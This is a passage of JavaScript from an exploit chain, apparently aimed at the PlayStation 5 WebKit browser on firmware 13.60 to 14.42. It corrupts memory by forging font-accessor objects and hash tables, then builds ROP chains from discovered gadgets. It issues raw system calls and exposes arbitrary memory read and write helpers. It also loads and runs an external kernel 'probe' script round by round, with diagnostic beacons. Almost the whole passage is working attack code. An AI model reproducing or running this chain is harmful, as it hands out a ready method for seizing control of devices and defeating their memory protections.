  gw16(P_OFF + 0x12, 0);
  gw32(P_OFF + 0x30, 0);
  // fake CSSFontAccessor
  gw64(ACC_OFF + 0x00, m + BigInt(O.vtable_trivial_font_accessor));
  gw32(ACC_OFF + 0x08, 0x100);
  gw64(ACC_OFF + 0x10, fAddr);
  // fake backend
  gw64(BK_OFF + 0x10, G(O.wk_pivot));
  // fake hash table + entry
  gw64(HT_OFF + 0x00, G(O.wk_ret_true));
  gw64(HT_OFF + 24, entryAddr);
  gw64(ENTRY_OFF, BigInt(LAYOUT.glyphValue));
  // fake font table
  gw32(T_OFF - 16, 0);
  gw32(T_OFF - 12, 2);
  gw32(T_OFF - 8, 1);
  gw32(T_OFF - 4, 2);
  gw32(T_OFF, 2);
  gw64(T_OFF + 8, pAddr);
  gw32(T_OFF + 16, LAYOUT.triggerChar >> 4);
  gw64(T_OFF + 24, pAddr);

  // Minimal chunk template: only FontRange entry 0 with accessor -> stage.
  const chunkBytes = new Uint8Array(L.chars);
  writeU32(chunkBytes, L.objects.ranges, 0);
  writeU32(chunkBytes, L.objects.ranges + 4, 0x7fffffff);
  writeU64(chunkBytes, L.objects.ranges + 8, accAddr);
  stageSetBytes(0x800, g);

  const doTrigger = async (label, ops, isFresh) => {
    stageSetBytes(0x800, g);
    const chain = ops.slice();
    const words = chain.concat(cleanTailR(sfAddr));
    if (CHAIN_OFF + words.length * 8 > stageSize) throw new Error('fullreloc chain too big ' + words.length);
    for (let i = 0; i < words.length; i += 1) stageSetU64(CHAIN_OFF + i * 8, words[i]);
    for (let i = 0; i < 0x40; i += 1) stageSetU8(RESULT_OFF + i, 0);
    if (isFresh) {
      logger.info(`[LAB] ${label} trigger start words=${words.length}`);
      const { res } = await freshRound(s, chunkBytes, label, 4);
      return res;
    }
    try { if (s.face && document.fonts && typeof document.fonts.delete === 'function') document.fonts.delete(s.face); } catch (e) {}
    s.face = null;
    const family2 = 'galberik_2_0_fake_font_fr_' + label + '_' + (++doTrigger.counter);
    logger.info(`[LAB] ${label} trigger start family=${family2} words=${words.length}`);
    const res = runFinalRound(s.runtime, family2);
    s.face = res.face;
    await labSleep(50);
    return res;
  };
  doTrigger.counter = 0;

  {
    const c = [];
    emitCall(c, { rax: 477n, args: [0x500000000n, 0x20000n, 3n, 0x1012n, -1n, 0n], address: syswrap, storeOff: RESULT_OFF + 0x00 });
    emitCall(c, { rax: 0n, args: [0n, 0n, 0n, 0n, 0n, 0n], address: libk + BigInt(O.lk_getpid), storeOff: RESULT_OFF + 0x08 });
    expBeacon('EXP_DIAG', `stage=init_trigger_start|words=${c.length}|pop_r8=0x${POP_R8_RVA.toString(16)}|pop_r9=0x${POP_R9_RVA.toString(16)}|pop_rsp=0x${POP_RSP_RVA.toString(16)}|gadget_source=${gadgetInfo.wk_pop_r8_ret.source}/${gadgetInfo.wk_pop_r9_ret.source}/${gadgetInfo.wk_pop_rsp_ret.source}|build=${buildId}`);
    markStage('init_trigger', 'start');
    try {
      const res = await doTrigger('init', c, true);
      const doneMmap = stageGetU64(RESULT_OFF + 0x00);
      const donePid = stageGetU64(RESULT_OFF + 0x08);
      logger.info(`[LAB] init done ok=${res.ok ? 1 : 0} mmap=0x${doneMmap.toString(16)} pid=0x${donePid.toString(16)} expect=0x${origPid.toString(16)}`);
      expBeacon('EXP_DIAG', `stage=init_trigger_done|ok=${res.ok ? 1 : 0}|mmap=0x${doneMmap.toString(16)}|pid=0x${donePid.toString(16)}|expect=0x${origPid.toString(16)}|build=${buildId}`);
      if (!res.ok) expBeacon('EXP_FAIL', `stage=init_trigger|msg=reclaim_failed|build=${buildId}`);
      markStage('init_trigger', `done ok=${res.ok ? 1 : 0} mmap=0x${doneMmap.toString(16)} pid=0x${donePid.toString(16)}`);
    } catch (e) {
      const msg = String(e && (e.stack || e.message) || e).slice(0, 500);
      logger.info('[LAB] init trigger error ' + msg);
      expBeacon('EXP_FAIL', `stage=init_trigger|msg=${msg}|build=${buildId}`);
      markStage('init_trigger', 'error ' + msg.slice(0, 120));
      return { ok: false, verdict: 'galberik: init trigger failed: ' + msg.slice(0, 120), experimental: true, engine: 'galberik' };
    }
    await labSleep(60);
  }

  // ===================== Galberik -> Kraken probe757 adapter =====================
  const KSHIFT = 0x1000;
  const KRAKEN_BASE = stageBase + BigInt(KSHIFT);
  const KRAKEN_BASE_NUM = Number(KRAKEN_BASE);
  const KR_STAGE_SIZE = 0x20000;
  const KR_HEAP_OFFSET = 0xd000;
  const RES_BASE = 0x1000;
  const TEMP_OFF = 0x2000;
  const TEMP_SIZE = 0xc000;
  const TEMP_ADDR = stageBase + BigInt(TEMP_OFF);
  let heap_top = KR_HEAP_OFFSET;
  let krakenCounter = 0;
  let beaconCount = 0;
  let lastLogBeacon = 0;

  const toBig = (v) => (typeof v === 'bigint' ? v : BigInt(v));
  const toNum = (v) => (typeof v === 'bigint' ? Number(v) : Number(v));

  const stageView = {
    getUint8(off) { return stageGetU8(KSHIFT + toNum(off)); },
    setUint8(off, v) { stageSetU8(KSHIFT + toNum(off), toNum(v) & 0xff); },
    getUint16(off, le) {
      const o = KSHIFT + toNum(off);
      const b0 = stageGetU8(o), b1 = stageGetU8(o + 1);
      return le === false ? ((b0 << 8) | b1) : (b0 | (b1 << 8));
    },
    setUint16(off, v, le) {
      const o = KSHIFT + toNum(off);
      const x = toNum(v) & 0xffff;
      if (le === false) { stageSetU8(o, (x >>> 8) & 0xff); stageSetU8(o + 1, x & 0xff); }
      else { stageSetU8(o, x & 0xff); stageSetU8(o + 1, (x >>> 8) & 0xff); }
    },
    getUint32(off, le) {
      const o = KSHIFT + toNum(off);
      const b = [stageGetU8(o), stageGetU8(o + 1), stageGetU8(o + 2), stageGetU8(o + 3)];
      if (le === false) return ((b[0] << 24) | (b[1] << 16) | (b[2] << 8) | b[3]) >>> 0;
      return (b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0;
    },
    setUint32(off, v, le) {
      const o = KSHIFT + toNum(off);
      const x = toNum(v) >>> 0;
      const b = le === false ? [(x >>> 24) & 0xff, (x >>> 16) & 0xff, (x >>> 8) & 0xff, x & 0xff]
                             : [x & 0xff, (x >>> 8) & 0xff, (x >>> 16) & 0xff, (x >>> 24) & 0xff];
      for (let i = 0; i < 4; i += 1) stageSetU8(o + i, b[i]);
    },
    getBigUint64(off, le) {
      const o = KSHIFT + toNum(off);
      let x = 0n;
      if (le === false) { for (let i = 0; i < 8; i += 1) x = (x << 8n) | BigInt(stageGetU8(o + i)); }
      else { for (let i = 7; i >= 0; i -= 1) x = (x << 8n) | BigInt(stageGetU8(o + i)); }
      return x;
    },
    setBigUint64(off, v, le) {
      const o = KSHIFT + toNum(off);
      let x = BigInt.asUintN(64, toBig(v));
      if (le === false) { for (let i = 7; i >= 0; i -= 1) { stageSetU8(o + i, Number(x & 0xffn)); x >>= 8n; } }
      else { for (let i = 0; i < 8; i += 1) { stageSetU8(o + i, Number(x & 0xffn)); x >>= 8n; } }
    },
  };

  const stageOffset = (addr, size) => {
    const v = toNum(addr), len = toNum(size);
    if (v < KRAKEN_BASE_NUM + KR_HEAP_OFFSET || v + len > KRAKEN_BASE_NUM + KR_STAGE_SIZE) {
      throw new RangeError('write outside stage arena ' + v.toString(16));
    }
    return v - KRAKEN_BASE_NUM;
  };
  const krMalloc = (size) => {
    const len = toNum(size);
    if (!(len > 0)) throw new RangeError('allocation size must be positive');
    const off = (heap_top + 15) & ~15;
    if (off + len > KR_STAGE_SIZE) throw new RangeError('stage heap exhausted');
    heap_top = off + len;
    for (let i = 0; i < len; i += 1) stageView.setUint8(off + i, 0);
    return KRAKEN_BASE_NUM + off;
  };
  const krWrite8 = (addr, value) => { stageView.setUint8(stageOffset(addr, 1), toNum(toBig(value)) & 0xff); };
  const krWrite16 = (addr, value) => { stageView.setUint16(stageOffset(addr, 2), toNum(toBig(value)) & 0xffff, true); };
  const krWrite32 = (addr, value) => { stageView.setUint32(stageOffset(addr, 4), Number(BigInt.asUintN(32, toBig(value))), true); };
  const krWrite64 = (addr, value) => {
    const off = stageOffset(addr, 8);
    const raw = BigInt.asUintN(64, toBig(value));
    stageView.setUint32(off, Number(raw & 0xffffffffn), true);
    stageView.setUint32(off + 4, Number((raw >> 32n) & 0xffffffffn), true);
  };
  const krWriteBuffer = (addr, buffer) => {
    const off = stageOffset(addr, buffer.length);
    for (let i = 0; i < buffer.length; i += 1) stageView.setUint8(off + i, buffer[i] & 0xff);
  };
  const krWriteString = (addr, text) => {
    const bytes = new TextEncoder().encode(String(text));
    const off = stageOffset(addr, bytes.length + 1);
    for (let i = 0; i < bytes.length; i += 1) stageView.setUint8(off + i, bytes[i]);
    stageView.setUint8(off + bytes.length, 0);
  };

  const cleanTailKr = cleanTailR(sfAddr);
  const triggerKrWords = (words, label) => {
    stageSetBytes(0x800, g);
    const all = words.concat(cleanTailKr);
    if (CHAIN_OFF + all.length * 8 > stageSize) throw new Error('kraken chain too big words=' + all.length);
    for (let i = 0; i < all.length; i += 1) stageSetU64(CHAIN_OFF + i * 8, all[i]);
    try { if (s.face && document.fonts && typeof document.fonts.delete === 'function') document.fonts.delete(s.face); } catch (e) {}
    s.face = null;
    const family2 = 'galberik_2_0_fake_font_kr_' + label + '_' + (++krakenCounter);
    const verbose = /^r(1[2-9][0-9]|[2-9][0-9][0-9])$/.test(label);
    if (verbose) logger.info(`[KR] trig-start ${label} words=${all.length}`);
    const res = runFinalRound(s.runtime, family2);
    s.face = res.face;
    if (verbose) logger.info(`[KR] trig-end ${label} ok=${res && res.ok ? 1 : 0}`);
    return res;
  };

  const REG_GADGETS = [G(O.wk_pop_rdi_ret), G(O.wk_pop_rsi_ret), G(O.wk_pop_rdx_ret), G(O.wk_pop_rcx_ret), POP_R8, POP_R9];
  const RESULT_SENTINEL = 0xdeadbeefdeadbeefn;
  const executeKrakenCalls = (calls, label) => {
    const words = [];
    for (let idx = 0; idx < calls.length; idx += 1) {
      const call = calls[idx];
      stageSetU64(RES_BASE + idx * 8, RESULT_SENTINEL);
      if (call && Array.isArray(call.raw)) {
        for (const w of call.raw) words.push(BigInt.asUintN(64, toBig(w)));
        continue;
      }
      words.push(G(O.wk_pop_rax_ret), BigInt.asUintN(64, toBig(call.rax === undefined ? 0 : call.rax)));
      const args = call.args || [];
      for (let i = 0; i < 6; i += 1) {
        words.push(REG_GADGETS[i], BigInt.asUintN(64, toBig(args[i] === undefined ? 0 : args[i])));
      }
      words.push(BigInt.asUintN(64, toBig(call.address)));
      if (args.length > 6) {
        // support one stack arg if a plan supplies args[6]
        words.push(G(O.wk_pop_rdi_ret), BigInt.asUintN(64, toBig(args[6])), G(O.wk_pop_rdi_ret), 0n);
      }
      words.push(G(O.wk_pop_rdi_ret), stageBase + BigInt(RES_BASE + idx * 8), G(O.wk_store_rax_ret));
    }
    logger.info(`[KR] exec ${label} calls=${calls.length} words=${words.length}`);
    let results = new Array(calls.length);
    for (let attempt = 0; attempt < 6; attempt += 1) {
      const res = triggerKrWords(words, attempt === 0 ? label : label + 'x' + attempt);
      for (let i = 0; i < calls.length; i += 1) {
        const v = stageGetU64(RES_BASE + i * 8);
        results[i] = v === RESULT_SENTINEL ? null : v;
      }
      if (results[0] !== null) return results;
      logger.info(`[KR] trigretry ${label} attempt=${attempt} ok=${res && res.ok ? 1 : 0}`);
    }
    return results;
  };

  let externalReadCount = 0;
  const readMemoryKr = (address, length, label) => {
    const addr = toNum(address), len = toNum(length);
    if (!(len > 0)) return new Uint8Array(0);
    if (addr >= KRAKEN_BASE_NUM && addr + len <= KRAKEN_BASE_NUM + KR_STAGE_SIZE) {
      const out = new Uint8Array(len);
      const off = addr - KRAKEN_BASE_NUM;
      for (let i = 0; i < len; i += 1) out[i] = stageView.getUint8(off + i);
      return out;
    }
    const out = new Uint8Array(len);
    let done = 0;
    while (done < len) {
      const chunk = Math.min(TEMP_SIZE, len - done);
      let copied = false;
      for (let attempt = 0; attempt < 6 && !copied; attempt += 1) {
        stageSetU64(RES_BASE, RESULT_SENTINEL);
        const c = [];
        emitCall(c, { rax: 0n, args: [TEMP_ADDR, BigInt(addr + done), BigInt(chunk), 0n, 0n, 0n], address: memcpyFn, storeOff: RES_BASE });
        externalReadCount += 1;
        const res = triggerKrWords(c, 'rm' + (externalReadCount % 1000));
        const rv = stageGetU64(RES_BASE);
        if (rv !== RESULT_SENTINEL) { copied = true; break; }
        logger.info(`[KR] trigretry rm${externalReadCount} attempt=${attempt} ok=${res && res.ok ? 1 : 0}`);
      }
      if (!copied) throw new Error('external read trigger failed');
      for (let i = 0; i < chunk; i += 1) out[done + i] = stageGetU8(TEMP_OFF + i);
      done += chunk;
    }
    return out;
  };
  const readBufferKr = (addr, len) => readMemoryKr(addr, len, 'read_buffer');

  const readU32Helper = (v, off) => ((v[off] | (v[off + 1] << 8) | (v[off + 2] << 16) | (v[off + 3] << 24)) >>> 0);
  const readU64Helper = (v, off) => BigInt(readU32Helper(v, off)) | (BigInt(readU32Helper(v, off + 4)) << 32n);
  const hex64Kr = (x) => '0x' + BigInt.asUintN(64, toBig(x)).toString(16).padStart(16, '0');
  const hex32Kr = (x) => (toNum(x) >>> 0).toString(16).padStart(8, '0');

  globalThis.impl = { lk_errno: O.lk_errno };
  const krTargets = {
    syscall_wrapper: Number(syswrap),
    errno_fn: Number(libk + BigInt(O.lk_errno)),
    libc_strerror: Number(ra.v2),
    notify_fn: Number(libk + BigInt(O.lk_notify)),
    pop_rax: Number(G(O.wk_pop_rax_ret)),
    pop_rdi: Number(G(O.wk_pop_rdi_ret)),
    pop_rsi: Number(G(O.wk_pop_rsi_ret)),
    pop_rdx: Number(G(O.wk_pop_rdx_ret)),
    pop_rcx: Number(G(O.wk_pop_rcx_ret)),
    pop_r8: Number(POP_R8),
    pop_r9: Number(POP_R9),
    store_rax: Number(G(O.wk_store_rax_ret)),
    ret: Number(G(O.wk_ret)),
    pop_rsp: Number(G(POP_RSP_RVA)),
  };
  globalThis.native_context = { targets: krTargets };
  globalThis.stage_view = stageView;
  globalThis.malloc = krMalloc;
  globalThis.free = () => {};
  globalThis.write8 = krWrite8;
  globalThis.write16 = krWrite16;
  globalThis.write32 = krWrite32;
  globalThis.write64 = krWrite64;
  globalThis.write_buffer = krWriteBuffer;
  globalThis.write_string = krWriteString;
  globalThis.read_memory = readMemoryKr;
  globalThis.read_buffer = readBufferKr;
  globalThis.read_uint32 = readU32Helper;
  globalThis.read_qword = readU64Helper;
  globalThis.to_bigint = toBig;
  globalThis.to_number = toNum;
  globalThis.hex64 = hex64Kr;
  globalThis.hex32 = hex32Kr;
  const __rawBeaconSync = globalThis.__krakenBeaconSync || (() => {});
  globalThis.send_beacon_sync = (tag, data) => {
    beaconCount += 1;
    lastLogBeacon = beaconCount;
    logger.info(`[KB${beaconCount}] ${tag}|${String(data).slice(0, 2400)}`);
    try { __rawBeaconSync(tag, data); } catch (ignore_raw_beacon) {}
  };
  globalThis.beacon = () => {};
  globalThis.flush_beacons = () => {};
  globalThis.poc_screen = (text) => { try { logger.info('[KS] ' + String(text).slice(0, 400)); } catch (e) {} };

  let tailDiagSent = false;
  const emitTailDiag = (when) => {
    if (tailDiagSent) return;
    const q = probeQ();
    if (!q) return;
    const hasState = (q.exploitReady !== undefined) || (q.lastDup !== undefined && q.lastDup >= 0) || (q.firstDup !== undefined && q.firstDup >= 0);
    if (!hasState) return;
    tailDiagSent = true;
    const tails = Array.isArray(q.tails) ? q.tails : [];
    const targets = Array.isArray(q.targets) ? q.targets : [];
    const cands = Array.isArray(q.candFds) ? q.candFds : [];
    let reason = 'unknown';
    if (q.exploitReady && q.hitFd >= 0) reason = 'tail_hit';
    else if (q.exploitReady) reason = 'tail_ready_no_hit';
    else if (tails.length > 0 && targets.length > 0) reason = 'tail_targets_not_ready';
    else if (tails.length > 0) reason = 'tail_no_targets';
    else if (targets.length > 0) reason = 'no_tail';
    else reason = 'no_tail_or_targets';
    const tailDesc = (q.leak && q.leak !== 'none' && q.leak !== 'n/a') ? String(q.leak).slice(0, 220) : '';
    expBeacon('EXP_TAILDIAG', `when=${when}|script=${globalThis.POC_SCRIPT || '?'}|ready=${q.exploitReady ? 1 : 0}|tails=${tails.length}|targets=${targets.length}|cands=${cands.length}|hit=${q.hitFd === undefined ? -1 : q.hitFd}|tailIdx=${q.tailIdx === undefined ? -1 : q.tailIdx}|fb=${q.fbCount || 0}|firstDup=${q.firstDup === undefined ? -1 : q.firstDup}|lastDup=${q.lastDup === undefined ? -1 : q.lastDup}|phase=${q.phase || '?'}|reason=${reason}|tail=${tailDesc}|build=${buildId}`);
  };
  globalThis.__krakenEmitTailDiag = emitTailDiag;

  // Run probe757/1410. Keep the shared probes unchanged; all extra diagnostics
  // below are emitted by the tester-only adapter.
  const RUN_LIMIT = globalThis.POC_ROUNDS || 193;
  try {
    markStage('probe_prepare', `script=${globalThis.POC_SCRIPT || '?'}|rounds=${RUN_LIMIT}`);
    if (typeof poc_prepare === 'function') poc_prepare();
    logger.info(`[KR] prepare done heap_top=0x${heap_top.toString(16)} plannedRounds=${globalThis.POC_ROUNDS}`);
    expBeacon('EXP_DIAG', `stage=probe_prepare_done|script=${globalThis.POC_SCRIPT || '?'}|plannedRounds=${globalThis.POC_ROUNDS}|heap_top=0x${heap_top.toString(16)}|build=${buildId}`);
    let previous = null;
    globalThis.POC_PREV = null;
    let roundsDone = 0;
    const totalPlanRounds = RUN_LIMIT;
    logger.info(`[KR] starting full probe rounds=${totalPlanRounds}`);
    for (let round = 0; round < totalPlanRounds; round += 1) {
      globalThis.POC_ROUND = round;
      globalThis.POC_PREV = previous;
      markStage('probe_round', `round=${round}/${totalPlanRounds}|phase=${probeQ() && probeQ().phase ? probeQ().phase : '?'}`);
      try {
        if (probeQ() && probeQ().sleep50) {
          const sb = readMemoryKr(probeQ().sleep50, 16, 'chkSleep');
          const good = sb[0] === 0 && sb[1] === 0 && sb[2] === 0 && sb[3] === 0 && sb[4] === 0 && sb[5] === 0 && sb[6] === 0 && sb[7] === 0 &&
                       sb[8] === 0x80 && sb[9] === 0xf0 && sb[10] === 0xfa && sb[11] === 0x02 && sb[12] === 0 && sb[13] === 0 && sb[14] === 0 && sb[15] === 0;
          if (!good) {
            const hx = Array.from(sb).map((x) => x.toString(16).padStart(2, '0')).join('');
            logger.info(`[KR] sleep50 bad before round=${round} hex=${hx}; fixing`);
            krWrite64(probeQ().sleep50, 0n); krWrite64(probeQ().sleep50 + 8, 50000000n);
          }
        }
      } catch (e) { logger.info('[KRSLEEPCHK] ' + String(e && e.message || e)); }
      if (probeQ() && probeQ().phase === 'restore_targets' && !globalThis.__krDiagDone) {
        globalThis.__krDiagDone = true;
        try {
          const sys = krTargets.syscall_wrapper;
          const mk = (rax, args) => ({ rax, address: sys, args });
          const fds = [
            ['gc', probeQ().gcFd], ['shm', probeQ().shmFd], ['xfer', probeQ().xferFd], ['shm2', probeQ().shm2Fd],
            ['sv0', probeQ().sv0], ['sv1', probeQ().sv1], ['zero', probeQ().zeroFd], ['kpM', probeQ().kpMaster],
            ['kpV', probeQ().kpVictim], ['hit', probeQ().hitFd], ['dup0', probeQ().firstDup], ['lastDup', probeQ().lastDup],
          ];
          const dc = fds.map(([, fd]) => mk(92, [fd, 3, 0]));
          const dr = executeKrakenCalls(dc, 'diagFd');
          let out = '';
          for (let i = 0; i < fds.length; i += 1) {
            let v = dr[i] === null ? 'null' : String(BigInt.asIntN(64, dr[i]));
            out += `|${fds[i][0]}=${fds[i][1]}:${v}`;
          }
          let sleepHex = '';
          try { const sb = readMemoryKr(probeQ().sleep50, 16, 'diagSleep'); sleepHex = Array.from(sb).map((x) => x.toString(16).padStart(2, '0')).join(''); } catch (e) { sleepHex = 'err:' + String(e).slice(0, 40); }
          logger.info(`[KRDIAG] fdgetfl${out}|sleepAddr=0x${Number(probeQ().sleep50).toString(16)}|sleepHex=${sleepHex}`);
          const idxSv1 = fds.findIndex((x) => x[0] === 'sv1');
          let sv1Flags = -1;
          try { if (dr[idxSv1] !== null) sv1Flags = Number(BigInt.asIntN(64, dr[idxSv1])); } catch (e) {}
          const dc2 = [];
          if (sv1Flags >= 0) dc2.push(mk(92, [probeQ().sv1, 4, sv1Flags | 4]));
          const tagBytes = Uint8Array.from([0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44]);
          write_buffer(probeQ().sPage + 0x800, tagBytes);
          write_buffer(probeQ().sPage + 0x900, new Uint8Array(8));
          write_buffer(probeQ().pat, tagBytes);
          write_buffer(probeQ().sPage, new Uint8Array(0x100));
          dc2.push(mk(4, [probeQ().sv0, probeQ().sPage + 0x800, 8]));
          dc2.push(mk(3, [probeQ().sv1, probeQ().sPage + 0x900, 8]));
          dc2.push(mk(478, [probeQ().xferFd, 0, 0]));
          dc2.push(mk(4, [probeQ().xferFd, probeQ().pat, 0x100]));
          dc2.push(mk(478, [probeQ().xferFd, 0, 0]));
          dc2.push(mk(3, [probeQ().xferFd, probeQ().sPage, 0x100]));
          dc2.push(mk(240, [probeQ().sleep50, 0]));
          const dr2 = executeKrakenCalls(dc2, 'diagIO');
          const s2 = dr2.map((x) => (x === null ? 'null' : String(BigInt.asIntN(64, x)))).join(',');
          let sockBack = '', xferBack = '';
          try { const b = readMemoryKr(probeQ().sPage + 0x900, 8, 'diagSock'); sockBack = Array.from(b).map((x) => x.toString(16).padStart(2, '0')).join(''); } catch (e) { sockBack = 'err:' + String(e).slice(0, 40); }
          try { const b = readMemoryKr(probeQ().sPage, 8, 'diagXfer'); xferBack = Array.from(b).map((x) => x.toString(16).padStart(2, '0')).join(''); } catch (e) { xferBack = 'err:' + String(e).slice(0, 40); }
          logger.info(`[KRDIAG] io sv1Flags=${sv1Flags}|ret=${s2}|sockBack=${sockBack}|xferBack=${xferBack}`);
        } catch (e) { logger.info('[KRDIAG] err ' + String(e && (e.stack || e.message) || e).slice(0, 300)); }
      }
      const calls = [{ rax: 0x14, address: krTargets.syscall_wrapper, args: [] }];
      try {
        const plan = typeof poc_run === 'function' ? poc_run() : null;
        if (plan) for (const c of plan) calls.push(c);
      } catch (e) { logger.info(`[KRERR] plan r${round} ${String(e && (e.stack || e.message) || e).slice(0, 500)}`); break; }
      logger.info(`[KR] r${round} calls=${calls.length}`);
      let results;
      try { results = executeKrakenCalls(calls, 'r' + round); }
      catch (e) { logger.info(`[KRERR] exec r${round} ${String(e && (e.stack || e.message) || e).slice(0, 500)}`); break; }
      previous = results; globalThis.POC_PREV = results; roundsDone += 1;
      if (round >= 124 || (round >= 15 && round <= 25)) logger.info(`[KR] r${round} post-exec pid=${results[0]}`);
      let done = false;
      try { if (typeof poc_done === 'function') done = poc_done() === true; }
      catch (e) { logger.info(`[KRERR] done r${round} ${String(e && (e.stack || e.message) || e).slice(0, 500)}`); break; }
      if (round < 5 || (round % 10) === 0 || round >= 124 || done || round + 1 >= totalPlanRounds) {
        logger.info(`[KR] r${round} done=${done ? 1 : 0} pid=${results[0]} extReads=${externalReadCount} beacons=${beaconCount}`);
      }
      try {
        if (probeQ() && probeQ().jxOk && !globalThis.__krSettledEntry) {
          globalThis.__krSettledEntry = true;
          logger.info('[KR] entry done, settling child 1200ms');
          await labSleep(1200);
          logger.info('[KR] settle after entry complete');
        }
        if (probeQ() && probeQ().phase === 'restore_targets' && probeQ().restoreIdx === 0 && !globalThis.__krSettledRestore) {
          globalThis.__krSettledRestore = true;
          logger.info('[KR] before restore, settling child 800ms');
          await labSleep(800);
          logger.info('[KR] settle before restore complete');
        }
      } catch (e) { logger.info('[KRSETTLE] ' + String(e && e.message || e)); }
      await labSleep(40);
      if (done) break;
    }
    emitTailDiag('finish');
    if (typeof poc_finish === 'function') { try { poc_finish(); } catch (e) { logger.info('[KRERR] finish ' + String(e && (e.stack || e.message) || e).slice(0, 400)); } }
    const ok = globalThis.PS5_PROBE_SUCCESS === true;
    const q = probeQ();
    const pid = q && q.pid ? q.pid : 0;
    const message = ok ? '' : String(globalThis.PS5_PROBE_MESSAGE || 'probe incomplete');
    if (ok && q && q.sPage) {
      try {
        const req = new Uint8Array(0xc30);
        writeU32(req, 0x10, 0xffffffff);
        writeU32(req, 0x2c, 1);
        const welcome = 'Welcome to Kraken 2.0!';
        for (let i = 0; i < welcome.length; i += 1) req[0x2d + i] = welcome.charCodeAt(i) & 0x7f;
        req[0x2d + welcome.length] = 0;
        write_buffer(q.sPage, req);
        executeKrakenCalls([{ rax: 0n, address: libk + BigInt(O.lk_notify), args: [0, q.sPage, 0xc30, 0, 0, 0] }], 'welcome');
        logger.info('[KR] success notification sent: ' + welcome);
      } catch (notifyError) {
        logger.info('[KR] success notification failed: ' + String(notifyError && (notifyError.message || notifyError)).slice(0, 200));
      }
    }
    logger.info(`[KR] finished rounds=${roundsDone} beacons=${beaconCount} extReads=${externalReadCount} success=${ok} message=${message}`);
    expBeacon('EXP_END', `success=${ok ? 1 : 0}|rounds=${roundsDone}|beacons=${beaconCount}|extReads=${externalReadCount}|pid=${pid}|phase=${q && q.phase ? q.phase : '?'}|message=${message}|build=${buildId}`);
    markStage('probe_done', `success=${ok ? 1 : 0}|message=${String(message).slice(0, 160)}`);
    try { expBeacon('VERDICT', String(pid || 0)); } catch (ignore_verdict) {}
    return { ok, verdict: ok ? String(pid) : message, pid, message, experimental: true, engine: 'galberik' };
  } catch (e) {
    const msg = String(e && (e.stack || e.message) || e).slice(0, 600);
    logger.info(`[KRERR] top ${msg}`);
    emitTailDiag('catch');
    try { expBeacon('EXP_FAIL', `stage=probe_loop|msg=${msg}|build=${buildId}`); expBeacon('VERDICT', 'GALBERIK_STOP|' + msg.slice(0, 160)); } catch (ignore_fail) {}
    markStage('probe_error', msg.slice(0, 160));
    return { ok: false, verdict: msg, experimental: true, engine: 'galberik' };
  }
}
//#endregion
//#region Experimental entry
async function krakenGalberikMain(probeSource) {
  globalThis.KRAKEN_GALBERIK_COMPAT = true;
  const rawExp = (tag, data) => { try { const raw = globalThis.__krakenBeaconSync; if (typeof raw === 'function') raw(tag, String(data)); } catch (ignore_exp) {} };
  const setStage = (stage, detail) => { try { if (typeof globalThis.__krakenSetStage === 'function') globalThis.__krakenSetStage(stage, detail || ''); } catch (ignore_stage) {} };
  const buildId = (typeof globalThis.__krakenBuild === 'string') ? globalThis.__krakenBuild : 'unknown';
  try {
    const fw = (typeof version !== 'undefined' && version.toString) ? version.toString() : (typeof FW_VERSION !== 'undefined' ? FW_VERSION : '');
    setStage('profile', 'fw=' + fw);
    let profile;
    try {
      profile = selectProfile(fw);
    } catch (e) {
      const msg = 'Unsupported firmware profile: ' + fw + ' (Galberik supports 13.60, 14.00, 14.10, 14.20, 14.22, 14.23, 14.40, 14.42)';
      logger.info('[KR] ' + msg);
      rawExp('EXP_FAIL', 'stage=profile|msg=' + msg);
      rawExp('VERDICT', 'GALBERIK_STOP|' + msg);
      return { ok: false, verdict: msg, experimental: true, engine: 'galberik' };
    }
    logger.info(`Firmware: ${profile.firmware}`);
    rawExp('EXP_START', `engine=galberik-experimental|fw=${fw}|script=${globalThis.POC_SCRIPT || '?'}|profile=${profile.firmware}|build=${buildId}|ua=${navigator.userAgent}`);
    const profileKeys = [
      'wk_ret', 'wk_pop_rax_ret', 'wk_pop_rdi_ret', 'wk_pop_rsi_ret', 'wk_pop_rdx_ret', 'wk_pop_rcx_ret',
      'wk_pop_r8_ret', 'wk_pop_r9_ret', 'wk_pop_rsp_ret', 'wk_store_rax_ret', 'wk_load_rax_rdi_ret',
      'wk_pop_r14_ret', 'wk_leave_ret', 'wk_ret_true', 'wk_pivot', 'wk_errno_got', 'wk_strerror_got',
      'lk_errno', 'lk_getpid', 'lk_notify', 'vtable_css_font_accessor', 'vtable_trivial_font_accessor',
      'add_rax_rcx_ret', 'push_rax_ret', 'jmp_rcx',
    ];
    const profileSummary = profileKeys.map((k) => `${k}=${typeof profile.offsets[k] === 'number' ? '0x' + profile.offsets[k].toString(16) : 'null'}`).join('|');
    rawExp('EXP_PROFILE', `fw=${fw}|profile=${profile.firmware}|build=${buildId}|discoverGadgets=${profile.discoverGadgets ? 1 : 0}|${profileSummary}`);
    if (typeof probeSource !== 'string' || !probeSource) throw new Error('missing probe source');
    const factory = new Function(
      probeSource +
        '\n;globalThis.poc_prepare=typeof poc_prepare==="function"?poc_prepare:undefined;' +
        'globalThis.poc_run=typeof poc_run==="function"?poc_run:undefined;' +
        'globalThis.poc_done=typeof poc_done==="function"?poc_done:undefined;' +
        'globalThis.poc_finish=typeof poc_finish==="function"?poc_finish:undefined;' +
        'globalThis.__krakenProbeState=function(){if(typeof p756!=="undefined")return p756;if(typeof p1410!=="undefined")return p1410;return null;};'
    );
    factory();
    globalThis.POC_SOURCE = null;
    if (typeof globalThis.poc_run !== 'function') throw new Error('probe compile failed (no poc_run)');
    logger.info(`Galberik experimental probe loaded: ${globalThis.POC_SCRIPT || '?'} rounds=${globalThis.POC_ROUNDS || '?'}`);
    setStage('userland', 'start');
    const s = await autoCalibrate();
    if (!s) throw new Error('autoCalibrate returned no state');
    rawExp('EXP_USERLAND', `success=1|build=${buildId}|module=0x${BigInt(s.runtime.moduleBase).toString(16)}|oob=0x${BigInt(s.runtime.oobBase).toString(16)}|chunk=0x${BigInt(s.runtime.chunk).toString(16)}|hit=${s.hitIndex}|spray=${s.spray ? s.spray.length : 0}`);
    setStage('userland', `done module=0x${BigInt(s.runtime.moduleBase).toString(16)} hit=${s.hitIndex}`);
    const res = await runDirectActions(s);
    return res || { ok: false, verdict: 'galberik: no result', experimental: true, engine: 'galberik' };
  } catch (e) {
    const msg = String(e && (e.stack || e.message) || e).slice(0, 700);
    logger.info('[KR] galberik fail ' + msg);
    globalThis.PS5_PROBE_SUCCESS = false;
